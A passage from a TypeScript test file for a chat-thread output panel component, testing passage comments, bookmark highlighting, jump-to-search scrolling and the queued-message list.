    Range.prototype.getBoundingClientRect = () => rect;
    Range.prototype.getClientRects = () => [rect] as unknown as DOMRectList;
    Element.prototype.scrollIntoView = vi.fn();
    Element.prototype.scrollTo = vi.fn() as never;
  });

  afterEach(() => {
    threadCommentStore.clear(SID);
    bookmarkStore.list = [];
    vi.unstubAllGlobals();
    Reflect.deleteProperty(Range.prototype, 'getBoundingClientRect');
    Reflect.deleteProperty(Range.prototype, 'getClientRects');
    Reflect.deleteProperty(document, 'caretRangeFromPoint');
    Reflect.deleteProperty(Element.prototype, 'scrollIntoView');
    Reflect.deleteProperty(Element.prototype, 'scrollTo');
    window.getSelection()?.removeAllRanges();
  });

  /** A range over `text` in message m1's row. */
  function passage(container: HTMLElement, text: string): Range {
    const row = container.querySelector('[data-msg-id="m1"]')!;
    const walker = document.createTreeWalker(row, NodeFilter.SHOW_TEXT);
    let node: Text | null;
    while ((node = walker.nextNode() as Text | null)) {
      const at = node.data.indexOf(text);
      if (at < 0) continue;
      const range = document.createRange();
      range.setStart(node, at);
      range.setEnd(node, at + text.length);
      return range;
    }
    throw new Error(`no ${text}`);
  }

  const paintedText = (name: string) => painted.get(name)?.ranges.map((r) => r.toString()) ?? [];

  it('comments on a selected passage, highlights it, and opens it again on a click', async () => {
    const { container } = render(OutputPanel, { sessionId: SID });
    const scroller = container.querySelector<HTMLElement>('.overflow-y-auto')!;
    await vi.waitFor(() => passage(container, 'Which port?'));

    window.getSelection()!.addRange(passage(container, 'Which port?'));
    await fireEvent.mouseUp(scroller);
    await fireEvent.click(await screen.findByText('Comment'));

    const box = await screen.findByRole('dialog', { name: 'New comment' });
    await vi.waitFor(() => expect(paintedText('grove-comment-open')).toEqual(['Which port?']));
    await fireEvent.input(within(box).getByRole('textbox'), { target: { value: '8080' } });
    await fireEvent.click(within(box).getByRole('button', { name: 'Add comment' }));

    expect(threadCommentStore.list(SID)).toEqual([expect.objectContaining({
      msgId: 'm1', messageUuid: 'u1', passage: 'Which port?', body: '8080',
      quote: { exact: 'Whichport?', prefix: 'UseRedis?', suffix: '' },
    })]);
    expect(screen.queryByRole('dialog')).toBeNull();
    await vi.waitFor(() => expect(paintedText('grove-comment')).toEqual(['Which port?']));

    // A click on the passage opens its box, with the comment in it.
    const inside = passage(container, 'port');
    document.caretRangeFromPoint = () => inside;
    await fireEvent.click(scroller.querySelector('[data-msg-id="m1"] p') ?? scroller, { clientX: 50, clientY: 25 });
    const edit = await screen.findByRole('dialog', { name: 'Edit comment' });
    expect(within(edit).getByRole('textbox')).toHaveValue('8080');

    await fireEvent.click(within(edit).getByRole('button', { name: 'Delete' }));
    expect(threadCommentStore.list(SID)).toEqual([]);
  });

  it('keeps a comment as it was when its box is cancelled', async () => {
    threadCommentStore.add(SID, {
      msgId: 'm1', messageUuid: 'u1', quote: { exact: 'UseRedis?', prefix: '', suffix: 'Whichport?' }, at: 0, passage: 'Use Redis?', body: 'No.',
    });
    const id = threadCommentStore.list(SID)[0].id;
    render(OutputPanel, { sessionId: SID });

    threadCommentStore.requestOpen(SID, id);
    const box = await screen.findByRole('dialog', { name: 'Edit comment' });
    await fireEvent.input(within(box).getByRole('textbox'), { target: { value: 'Maybe' } });
    await fireEvent.keyDown(within(box).getByRole('textbox'), { key: 'Escape' });

    expect(screen.queryByRole('dialog')).toBeNull();
    expect(threadCommentStore.list(SID)[0].body).toBe('No.');
    expect(threadCommentStore.openRequest).toBeNull();
    // Shown: the thread scrolled to the passage.
    expect(Element.prototype.scrollTo).toHaveBeenCalled();
  });

  it('opens a new box on the words selected, though the last one was on the same words', async () => {
    messageStore.messagesBySession = { [SID]: [{ kind: 'text', id: 'm1', text: 'Redis here. Redis there.', uuid: 'u1' }] };
    const { container } = render(OutputPanel, { sessionId: SID });
    const scroller = container.querySelector<HTMLElement>('.overflow-y-auto')!;
    await vi.waitFor(() => passage(container, 'Redis'));
    const openAt = () => painted.get('grove-comment-open')?.ranges.map((r) => r.startOffset) ?? [];

    const first = passage(container, 'Redis');
    window.getSelection()!.addRange(first);
    await fireEvent.mouseUp(scroller);
    await fireEvent.click(await screen.findByText('Comment'));
    await screen.findByRole('dialog', { name: 'New comment' });
    await vi.waitFor(() => expect(openAt()).toEqual([first.startOffset]));

    const second = passage(container, 'Redis there.');
    second.setEnd(second.startContainer, second.startOffset + 'Redis'.length);
    window.getSelection()!.removeAllRanges();
    window.getSelection()!.addRange(second);
    await fireEvent.mouseUp(scroller);
    await fireEvent.click(await screen.findByText('Comment'));
    await vi.waitFor(() => expect(openAt()).toEqual([second.startOffset]));
    expect(second.startOffset).not.toBe(first.startOffset);
  });

  it('loads an older message to show a comment made on it', async () => {
    const made = threadCommentStore.add(SID, {
      msgId: 'msg-of-an-earlier-run', messageUuid: 'u0', quote: { exact: 'Oldquestion?', prefix: '', suffix: '' }, at: 0, passage: 'Old question?', body: 'Yes',
    });
    vi.mocked(window.groveBench.findEventIndexByUuid).mockResolvedValueOnce(0);
    const load = vi.spyOn(messageStore, 'loadOlderUntil').mockImplementation(async () => {
      messageStore.messagesBySession = {
        [SID]: [{ kind: 'text', id: 'm0', text: 'Old question?', uuid: 'u0' }, ...messageStore.getMessages(SID)],
      };
    });
    onTestFinished(() => load.mockRestore());
    render(OutputPanel, { sessionId: SID });

    threadCommentStore.requestOpen(SID, made.id);

    await screen.findByRole('dialog', { name: 'Edit comment' });
    expect(load).toHaveBeenCalledWith(SID, 0);
    await vi.waitFor(() => expect(paintedText('grove-comment-open')).toEqual(['Old question?']));
  });

  it('says so when a comment\'s passage is not in the thread, and opens no box', async () => {
    const made = threadCommentStore.add(SID, {
      msgId: null, messageUuid: 'u-gone', quote: { exact: 'Gonetext', prefix: '', suffix: '' }, at: 0, passage: 'Gone text', body: 'x',
    });
    render(OutputPanel, { sessionId: SID });

    threadCommentStore.requestOpen(SID, made.id);

    const notice = await screen.findByTestId('missing-comment');
    expect(within(notice).getByText('Gone text')).toBeInTheDocument();
    expect(screen.queryByRole('dialog')).toBeNull();
    expect(threadCommentStore.draft(SID)).toBeNull();
    await fireEvent.click(within(notice).getByRole('button', { name: 'Dismiss' }));
    expect(screen.queryByTestId('missing-comment')).toBeNull();
  });

  it("highlights the thread's bookmarked passages, an old one by its text", async () => {
    bookmarkStore.list = [
      { id: 'b1', sessionId: SID, repoPath: '/r', sessionLabel: 'x', messageUuid: 'u1', eventIndex: null,
        selectedText: 'Which port?', quote: { exact: 'Whichport?', prefix: 'UseRedis?', suffix: '' }, createdAt: 0 },
      { id: 'b2', sessionId: SID, repoPath: '/r', sessionLabel: 'x', messageUuid: 'u1', eventIndex: null,
        selectedText: 'Use Redis?', createdAt: 0 },
      // Another thread's, and one from the diff view (no message): not here.
      { id: 'b3', sessionId: 'other', repoPath: '/r', sessionLabel: 'x', messageUuid: 'u1', eventIndex: null, selectedText: 'Use', createdAt: 0 },
      { id: 'b4', sessionId: SID, repoPath: '/r', sessionLabel: 'x', messageUuid: null, eventIndex: null, selectedText: 'Redis', createdAt: 0 },
    ];
    render(OutputPanel, { sessionId: SID });

    await vi.waitFor(() => expect(paintedText('grove-bookmark').sort()).toEqual(['Use Redis?', 'Which port?']));

    // Taken away with the bookmark.
    bookmarkStore.list = bookmarkStore.list.filter((b) => b.id !== 'b1');
    await vi.waitFor(() => expect(paintedText('grove-bookmark')).toEqual(['Use Redis?']));
  });

  it('highlights a bookmarked passage of a message with no uuid, found by its place', async () => {
    const session = 'no-uuid';
    store.activeSessionId = session;
    messageStore.setHistoryLoaded(session, true);
    messageStore.setViewMode(session, 'detailed');
    messageStore.replayEvents(session, [
      { type: 'user_message', text: 'go', uuid: 'u' },
      { type: 'error', message: 'The disk is full' },
    ]);
    const at = (eventIndex: number, selectedText: string): Bookmark =>
      ({ id: `b${eventIndex}`, sessionId: session, repoPath: '/r', sessionLabel: 'x', messageUuid: null, eventIndex, selectedText, createdAt: 0 });
    // The second is on what had the prompt's place before.
    bookmarkStore.list = [at(1, 'disk is full'), at(0, 'an old error')];
    render(OutputPanel, { sessionId: session });

    await vi.waitFor(() => expect(paintedText('grove-bookmark')).toEqual(['disk is full']));
    messageStore.destroySession(session);
  });

  describe('a jump', () => {
    const scrolledTo = () => vi.mocked(Element.prototype.scrollTo).mock.calls.at(-1)?.[0] as unknown as ScrollToOptions | undefined;
    beforeEach(() => {
      vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
      vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('m1');
      // The row is far taller than the view; a passage is a line 2000px down.
      Range.prototype.getBoundingClientRect = () => {
        const top = 2000 - screen.getByLabelText('Messages').scrollTop;
        return { top, bottom: top + 16, height: 16 } as DOMRect;
      };
    });
    afterEach(() => {
      vi.restoreAllMocks();
      messageStore.pendingJumpBySession = {};
      mockGroveBench.searchEventHistory.mockReset().mockResolvedValue([]);
    });
    function open() {
      const { container } = render(OutputPanel, { sessionId: SID });
      const el = container.querySelector<HTMLElement>('.overflow-y-auto')!;
      Object.defineProperty(el, 'scrollHeight', { configurable: true, value: 5000 });
      Object.defineProperty(el, 'clientHeight', { configurable: true, value: 600 });
      return container;
    }
    const bash = (result: string): ChatMessage =>
      ({ kind: 'tool_call', id: 'm1', toolName: 'Bash', toolInput: { command: 'npm test' }, toolUseId: 't', uuid: 'u1', pending: false, result });
    const lines = Array.from({ length: 80 }, (_, i) => `line ${i + 1}.`).join('\n');

    it('to a bookmark goes to its text, not to the middle of its message', async () => {
      bookmarkStore.list = [{ id: 'b1', sessionId: SID, repoPath: '/r', sessionLabel: 'x', messageUuid: 'u1', eventIndex: 0, selectedText: 'Which port?', createdAt: 0 }];
      open();
      messageStore.requestJump(SID, { eventIndex: 0, uuid: 'u1', bookmarkId: 'b1' });
      await vi.waitFor(() => expect(scrolledTo()?.top).toBe(1800));
      expect(Element.prototype.scrollIntoView).not.toHaveBeenCalled();
    });

    it.each(['detailed', 'summary'] as const)('to a search result shows the output the text is in, in %s', async (mode) => {
      messageStore.setViewMode(SID, mode);
      messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'p', text: 'go', uuid: 'up' }, bash(lines)] };
      mockGroveBench.searchEventHistory.mockResolvedValue([{ eventIndex: 1, kind: 'tool', snippet: 'line 61.' }]);
      const container = open();
      expect(container).not.toHaveTextContent('line 61.');
      await fireEvent.keyDown(window, { key: 'f', ctrlKey: true });
      await fireEvent.input(await screen.findByPlaceholderText('Search full history...'), { target: { value: 'LINE 61.' } });

      await fireEvent.click(await screen.findByRole('option'));

      await vi.waitFor(() => expect(scrolledTo()?.top).toBe(1800));
      expect(container).toHaveTextContent('line 61.');
    });

    it("from the thread finder goes to the text it searched for, or to the message when it isn't in it as drawn", async () => {
      open();
      messageStore.requestJump(SID, { eventIndex: 0, uuid: null, bookmarkId: '', searched: 'which PORT' });
      await vi.waitFor(() => expect(scrolledTo()?.top).toBe(1800));

      // Typed as its Markdown, which the row shows without the marks.
      vi.mocked(Element.prototype.scrollTo).mockClear();
      messageStore.requestJump(SID, { eventIndex: 0, uuid: null, bookmarkId: '', searched: '**which** port' });
      await vi.waitFor(() => expect(scrolledTo()?.top).toBe(1800));
      expect(Element.prototype.scrollIntoView).not.toHaveBeenCalled();

      messageStore.requestJump(SID, { eventIndex: 0, uuid: null, bookmarkId: '', searched: 'not in the row' });
      await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
    });
  });

  it('paints nothing while another thread is open', async () => {
    bookmarkStore.list = [{ id: 'b1', sessionId: SID, repoPath: '/r', sessionLabel: 'x', messageUuid: 'u1', eventIndex: null, selectedText: 'Use Redis?', createdAt: 0 }];
    render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(paintedText('grove-bookmark')).toEqual(['Use Redis?']));

    store.activeSessionId = 'another';
    await vi.waitFor(() => expect(painted.has('grove-bookmark')).toBe(false));
  });
});

describe('OutputPanel: the queue at the end of the thread', () => {
  beforeEach(() => {
    messageStore.destroyAllSessions();
    store.activeSessionId = SID;
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'Fix it' }, { kind: 'text', id: 't1', text: 'On it', uuid: '' }] };
    messageStore.setIsRunning(SID, true);
  });
  afterEach(() => messageStore.destroyAllSessions());
  const queue = (text: string) => messageStore.submitMessage(SID, { displayText: text, outgoing: text });

  it.each(['detailed', 'summary', 'focus'] as const)('comes after the thread in %s', (mode) => {
    messageStore.setViewMode(SID, mode);
    messageStore.streamingText = { [SID]: 'Writing this now' };
    queue('and the docs');
    const { getByText, getByTestId, container } = render(OutputPanel, { sessionId: SID });
    const list = getByTestId('message-queue');
    expect(within(list).getByText('and the docs')).toBeInTheDocument();
    const last = [...container.querySelectorAll('[data-msg-id]')].at(-1)!;
    expect(last.compareDocumentPosition(list) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    expect(getByText(/Writing this now/).compareDocumentPosition(list) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
  });

  it('stays in view as it grows, but leaves a reader who scrolled up in place', async () => {
    const observed = new Map<Element, () => void>();
    vi.stubGlobal('ResizeObserver', class {
      constructor(private cb: () => void) {}
      observe(node: Element) { observed.set(node, this.cb); }
      unobserve() {}
      disconnect() {}
    });
    onTestFinished(() => { vi.unstubAllGlobals(); });
    queue('one');
    const { container, getByTestId, findByTitle } = render(OutputPanel, { sessionId: SID });
    const el = container.querySelector<HTMLElement>('[aria-label="Messages"]')!;
    let height = 3000;
    Object.defineProperty(el, 'scrollHeight', { configurable: true, get: () => height });
    Object.defineProperty(el, 'clientHeight', { configurable: true, value: 500 });
    await new Promise((r) => requestAnimationFrame(() => r(undefined)));
    const resized = [...observed].find(([node]) => node !== el && node.contains(getByTestId('message-queue')))![1];

    height = 3040;
    resized();
    expect(el.scrollTop).toBe(3040);

    el.scrollTop = 1000;
    await fireEvent.scroll(el);
    await findByTitle('Scroll to bottom');
    height = 3080;
    resized();
    expect(el.scrollTop).toBe(1000);
  });

  it('is named on the Bottom button when scrolled up, which queuing leaves where it is', async () => {
    queue('one');
    const { container, findByTitle } = render(OutputPanel, { sessionId: SID });
    const el = container.querySelector<HTMLElement>('[aria-label="Messages"]')!;
    Object.defineProperty(el, 'scrollHeight', { configurable: true, value: 3000 });
    Object.defineProperty(el, 'clientHeight', { configurable: true, value: 500 });
    await new Promise((r) => requestAnimationFrame(() => r(undefined)));
    el.scrollTop = 1000;
    await fireEvent.scroll(el);
    const button = await findByTitle('Scroll to bottom');
    expect(button).toHaveTextContent('1 queued');

    queue('two');
    await tick();
    expect(button).toHaveTextContent('2 queued');
    expect(el.scrollTop).toBe(1000);
    messageStore.markSessionStopped(SID);
    await tick();
    expect(button).toHaveTextContent('2 queued, paused');
  });
});
